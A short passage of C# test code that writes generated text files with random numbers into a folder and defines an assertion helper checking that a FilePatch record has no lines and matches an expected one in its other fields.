                text.Append(stem).Append(' ').Append(index).Append(' ').Append(line).Append(' ').Append(random.NextInt64()).Append('\n');
            }

            File.WriteAllText(Path.Combine(folder, $"{stem}-{index:D4}.txt"), text.ToString());
        }
    }
}

internal static class FilePatchAssertions
{
    /// <summary>Every field as expected, and no line.</summary>
    public static void ShouldBeLikeNoLines(this FilePatch actual, FilePatch expected)
    {
        actual.Lines.ShouldBeEmpty();
        (actual with { Lines = expected.Lines }).ShouldBe(expected);
    }
}
